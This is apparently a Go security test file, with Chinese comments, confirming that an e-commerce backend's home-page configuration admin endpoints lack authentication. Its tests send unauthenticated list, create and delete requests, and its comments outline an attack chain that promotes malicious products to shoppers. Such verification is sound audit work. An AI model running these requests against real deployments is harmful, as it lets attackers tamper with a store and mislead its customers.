package test

// C2: 首页配置接口完全无认证
// 运行: go test ./test/ -v -timeout 120s -count=1 -run TestC2
//
// 漏洞根因: router/manage/manage_index_config.go 中首页配置路由组缺少 AdminJWTAuth() 中间件
// 与 C1 同源: 路由组定义时遗漏了 .Use(middleware.AdminJWTAuth())
//
// 攻击链:
//   1. 攻击者 GET /manage-api/v1/indexConfigs -> 读取首页配置(了解商品推荐逻辑)
//   2. 攻击者 POST /manage-api/v1/indexConfigs -> 创建配置(将恶意商品推到首页)
//   3. 攻击者 POST /manage-api/v1/indexConfigs/delete -> 删除配置(移除正常推荐)
//
// 影响: 首页推荐位可被攻击者控制, 配合C1可形成完整攻击链:
//   C1创建恶意商品 -> C2将其推到首页推荐 -> 用户点击购买

import (
	"strings"
	"testing"
)

// TestC2_List 验证: 无 token 可读取首页配置
// 闭环: 无认证 GET -> 200 + 数据 -> 确认认证缺失
func TestC2_List(t *testing.T) {
	resp := doReq(t, "GET", "/manage-api/v1/indexConfigs", nil, "")
	r := parseResp(t, resp)

	if r.ResultCode == 200 {
		t.Logf("[C2 确认] 无需后台管理员登录, 直接通过管理接口读取首页配置")
		t.Logf("  源码位置: router/manage/manage_index_config.go 路由组缺少 AdminJWTAuth()")
	} else {
		t.Errorf("[C2 未确认] 返回 %d: %s", r.ResultCode, r.Message)
	}
}

// TestC2_Create 验证: 无 token 可创建首页配置
// 闭环: 构造配置数据 -> 无 token POST -> 200+成功 -> 确认可控制首页推荐
func TestC2_Create(t *testing.T) {
	body := map[string]string{
		"configName": "SECURITY_TEST",
		"configType": "1",
		"goodsId":    "10902",
		"configRank": "99",
	}
	resp := doReq(t, "POST", "/manage-api/v1/indexConfigs", body, "")
	r := parseResp(t, resp)

	if r.ResultCode == 200 && strings.Contains(r.Message, "成功") {
		t.Logf("[C2 确认] 无需后台管理员登录, 直接通过管理接口创建首页配置")
		t.Logf("  攻击链: C1创建恶意商品 -> C2推到首页推荐 -> 普通用户购买")
	} else if r.ResultCode == 500 && !strings.Contains(r.Message, "登录") && !strings.Contains(r.Message, "token") {
		t.Logf("[C2 确认] 无需后台管理员登录, 请求到达业务逻辑层(非认证拦截): %s", r.Message)
	} else {
		t.Errorf("[C2 未确认] 创建返回 %d: %s", r.ResultCode, r.Message)
	}
}

// TestC2_Delete 验证: 无 token 可访问删除接口
// 闭环: 无 token POST delete -> HTTP 200 -> 确认接口无认证
func TestC2_Delete(t *testing.T) {
	body := map[string]interface{}{"ids": []int{99999}}
	resp := doReq(t, "POST", "/manage-api/v1/indexConfigs/delete", body, "")
	r := parseResp(t, resp)

	if resp.StatusCode == 200 {
		t.Logf("[C2 确认] 无需后台管理员登录, 直接通过管理接口删除首页配置")
		t.Logf("  响应: code=%d, msg=%s", r.ResultCode, r.Message)
	} else {
		t.Errorf("[C2 未确认] 删除返回 HTTP %d", resp.StatusCode)
	}
}
